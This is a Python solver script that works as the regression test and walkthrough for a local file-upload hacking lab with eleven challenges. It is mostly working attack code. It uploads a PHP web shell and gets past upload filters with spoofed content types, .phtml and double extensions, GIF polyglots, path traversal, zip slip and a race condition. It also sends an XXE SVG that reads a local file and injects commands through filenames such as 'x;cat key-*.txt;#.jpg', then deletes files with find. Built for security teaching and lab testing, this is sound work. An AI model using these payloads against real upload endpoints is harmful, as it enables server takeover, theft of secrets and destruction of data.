#!/usr/bin/env python3
"""Solves every challenge of the file upload lab the intended way, over HTTP only.

    python3 labs/file-upload/tests/solve.py                 # all eleven
    python3 labs/file-upload/tests/solve.py drying labels   # only these

It is the lab's regression test and, read top to bottom, a compact walkthrough. Spoilers.
"""
import io
import os
import re
import sys
import threading
import time
import urllib.parse
import zipfile

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE  # noqa: E402

LAB = "file-upload"
APP = os.environ.get("UPLOAD_APP_URL", "http://127.0.0.1:8280")
URLS = [APP]

SHELL = b"<?php system($_GET[0]); ?>"
GIF = b"GIF89a"
web = Client(APP)


def need(condition, message):
    if not condition:
        raise AssertionError(message)


def one_flag(text, what):
    found = set(FLAG_RE.findall(text))
    need(len(found) == 1, "%s: expected one flag, found %d in %r" % (what, len(found), text[-300:]))
    return found.pop()


def send(tray, filename, content, kind="application/octet-stream", client=None, **fields):
    """Hands a file to a tray, the way its form does. Returns the page that comes back."""
    boundary = "----stopbath" + os.urandom(8).hex()
    body = b""
    for name, value in fields.items():
        body += ("--%s\r\nContent-Disposition: form-data; name=\"%s\"\r\n\r\n%s\r\n" % (boundary, name, value)).encode()
    body += ("--%s\r\nContent-Disposition: form-data; name=\"file\"; filename=\"%s\"\r\nContent-Type: %s\r\n\r\n" % (boundary, filename, kind)).encode()
    body += content + ("\r\n--%s--\r\n" % boundary).encode()
    return (client or web).request("POST", "/" + tray, data=body, headers={"Content-Type": "multipart/form-data; boundary=" + boundary}).text


def ask(tray, name, command=None):
    """Asks the tray for a file it keeps. With a command, for a shell that is already there."""
    return web.get("/%s/files/%s" % (tray, urllib.parse.quote(name)), params={"0": command} if command else None)


def key(tray, name):
    """Ten keys are in a file with a random name: it takes a command to find it and read it. Then tidy up."""
    need(re.search(r"key-[0-9a-f]{12}\.txt", ask(tray, name, "ls").text), "%s: a listing of the folder should show the key file" % tray)
    flag = one_flag(ask(tray, name, "cat key-*.txt").text, tray)
    ask(tray, name, "find files -type f -delete")
    return flag


def only_sent(tray, name):
    """A file that is kept but not run comes back as its own source."""
    reply = ask(tray, name, "id")
    return reply.status == 200 and "<?php" in reply.text and "uid=" not in reply.text


# 1 ---------------------------------------------------------------------------------------
def counter():
    """The check is a script on the page. Requests that do not come from the page skip it."""
    need("test(picked.name)" in web.get("/counter").text, "the page should check the name in the browser")
    need("Accepted" in send("counter", "shell.php", SHELL), "the server should take anything")
    return key("counter", "shell.php")


# 2 ---------------------------------------------------------------------------------------
def proofs():
    """The kind of file is whatever the request says it is."""
    need("was sent as" in send("proofs", "shell.php", SHELL, "application/x-php"), "a file sent as PHP should be refused")
    need("Accepted" in send("proofs", "shell.php", SHELL, "image/png"), "a file sent as a picture should be taken")
    return key("proofs", "shell.php")


# 3 ---------------------------------------------------------------------------------------
def prints():
    """A list of banned extensions is only as good as its memory: .phtml and .phar are run too."""
    for name in ("shell.php", "shell.PHP", "shell.php5", "shell.pht"):
        need("does not print" in send("prints", name, SHELL), "%s should be refused" % name)
    need("Accepted" in send("prints", "shell.phtml", SHELL), ".phtml should be taken")
    return key("prints", "shell.phtml")


# 4 ---------------------------------------------------------------------------------------
def negatives():
    """The name has to contain a picture's extension. Nobody said where."""
    need("scanned as" in send("negatives", "shell.php", SHELL), "a name with no picture extension should be refused")
    need("Accepted" in send("negatives", "shell.jpg.php", SHELL), "a double extension should be taken")
    return key("negatives", "shell.jpg.php")


# 5 ---------------------------------------------------------------------------------------
def scans():
    """The first bytes are a picture's. The rest, and the name, are not looked at."""
    need("does not start like" in send("scans", "shell.php", SHELL), "PHP alone should be refused")
    need("Accepted" in send("scans", "scan.php", GIF + SHELL), "a file that starts like a GIF should be taken")
    return key("scans", "scan.php")


# 6 ---------------------------------------------------------------------------------------
def retouch():
    """".php" is taken out of the name once. What is left can be ".php" again."""
    need("files/shell</code>" in send("retouch", "shell.php", SHELL) and only_sent("retouch", "shell"), "the extension should be taken off")
    need("files/shell.php</code>" in send("retouch", "shell.p.phphp", SHELL), "the name should come back together")
    return key("retouch", "shell.php")


# 7 ---------------------------------------------------------------------------------------
def albums():
    """Nothing runs in the inbox, but "save as" is a path: ../ puts the file next to the inbox."""
    send("albums", "shell.php", SHELL)
    need(only_sent("albums", "inbox/shell.php"), "nothing in the inbox should be run")
    need("Accepted" in send("albums", "shell.php", SHELL, save_as="../shell.php"), "a path should be accepted as a name")
    return key("albums", "shell.php")


# 8 ---------------------------------------------------------------------------------------
def drying():
    """The file is kept, then checked, then deleted. In between it is there."""
    said = {}
    upload = threading.Thread(target=lambda: said.update(page=send("drying", "shell.php", SHELL, client=Client(APP))))
    upload.start()
    flag, deadline = None, time.monotonic() + 6
    try:
        while flag is None and time.monotonic() < deadline:
            found = FLAG_RE.search(ask("drying", "shell.php", "cat key-*.txt").text)
            flag = found.group(0) if found else None
            time.sleep(0.05)
    finally:
        upload.join()
    need("taken down" in said.get("page", ""), "the scanner should refuse the file in the end")
    need(ask("drying", "shell.php").status == 404, "the file should be gone afterwards")
    need(flag, "the file should be reachable while the scanner is looking at it")
    return flag


# 9 ---------------------------------------------------------------------------------------
def contact():
    """Every entry of the zip is written where its name says. A name can start with ../"""
    def packed(name):
        archive = io.BytesIO()
        with zipfile.ZipFile(archive, "w", zipfile.ZIP_DEFLATED) as z:
            z.writestr(name, SHELL)
        return archive.getvalue()
    need("comes as a .zip" in send("contact", "shell.php", SHELL), "only archives should be taken")
    page = send("contact", "sheet.zip", packed("inside.php"))
    sheet = re.search(r"files/(sheets/[0-9a-f]{6})/", page)
    need(sheet and only_sent("contact", sheet.group(1) + "/inside.php"), "nothing in the sheets should be run")
    need("Accepted" in send("contact", "sheet.zip", packed("../../shell.php")), "the archive should be unpacked")
    return key("contact", "shell.php")


# 10 --------------------------------------------------------------------------------------
def frames():
    """The drawing is parsed with entities switched on, and its title is shown."""
    need("Frames are .svg" in send("frames", "shell.php", SHELL), "only drawings should be taken")
    drawing = (b'<?xml version="1.0"?>\n<!DOCTYPE svg [<!ENTITY key SYSTEM "file:///srv/stopbath/frames/secret.txt">]>\n'
               b'<svg xmlns="http://www.w3.org/2000/svg" width="40" height="30"><title>&key;</title></svg>\n')
    return one_flag(send("frames", "frame.svg", drawing, "image/svg+xml"), "frames")


# 11 --------------------------------------------------------------------------------------
def labels():
    """The content is checked twice and never run. The name is put in a command line."""
    need("Prints are" in send("labels", "shell.php", GIF + SHELL), "a .php should be refused")
    need("does not start like" in send("labels", "shell.jpg", SHELL), "a picture that is not one should be refused")
    send("labels", "shell.php.jpg", GIF + SHELL)
    need(ask("labels", "prints/shell.php.jpg", "id").text.startswith("GIF89a<?php"), "a kept print should be sent as it is")
    page = send("labels", "x;cat key-*.txt;#.jpg", GIF)
    send("labels", "x;find files -type f -delete;#.jpg", GIF)
    return one_flag(page, "labels")


CHALLENGES = [
    ("counter", counter), ("proofs", proofs), ("prints", prints), ("negatives", negatives), ("scans", scans), ("retouch", retouch),
    ("albums", albums), ("drying", drying), ("contact", contact), ("frames", frames), ("labels", labels),
]


# What must NOT work: a tray must not give away another tray's key.
def isolation():
    problems = []
    send("counter", "shell.php", SHELL)
    everything = ask("counter", "shell.php", "cat /srv/stopbath/*/key-*.txt /srv/stopbath/*/secret.txt /var/lib/websec/seed/* 2>&1").text
    if len(set(FLAG_RE.findall(everything))) != 1:
        problems.append("a command run by counter reads %d keys instead of its own" % len(set(FLAG_RE.findall(everything))))
    if not os.environ.get("WEBSEC_HARNESS") and "hashes" in ask("counter", "shell.php", "cat /run/websec/registry/*.json 2>&1").text:
        problems.append("a tray can read the hub's registry")
    ask("counter", "shell.php", "find files -type f -delete")
    # a picture by name is never run, wherever it is kept (and each tray is left as it was found)
    tidy = {"proofs": lambda: send("proofs", "shell.php", SHELL, "image/png"), "negatives": lambda: send("negatives", "shell.jpg.php", SHELL),
            "scans": lambda: send("scans", "shell.php", GIF + SHELL)}
    for tray, shell in (("proofs", "shell.php"), ("negatives", "shell.jpg.php"), ("scans", "shell.php")):
        send(tray, "shell.jpg", GIF + SHELL, "image/jpeg")
        if "uid=" in ask(tray, "shell.jpg", "id").text:
            problems.append("%s runs a file called .jpg" % tray)
        tidy[tray]()
        ask(tray, shell, "find files -type f -delete")
    send("labels", "shell.jpg", GIF + SHELL, "image/jpeg")
    if "uid=" in ask("labels", "prints/shell.jpg", "id").text:
        problems.append("labels runs a file called .jpg")
    send("labels", "x;find files -type f -delete;#.jpg", GIF)
    send("drying", "poly.php", GIF + SHELL)
    if ask("drying", "poly.php").status != 404:
        problems.append("drying keeps a .php that starts like a GIF")
    for path in ("/counter/files/..%2fkey", "/counter/files/..%2f..%2fproofs%2ffiles%2fshell.jpg", "/frames/files/..%2fsecret.txt"):
        if FLAG_RE.search(web.get(path).text) or web.get(path).status == 200:
            problems.append("%s is served" % path)
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver()
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation()
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        results += [("isolation", None, 0.0, problem) for problem in problems]
    return results


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        if error:
            failed += 1
        print("%-4s %-14s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
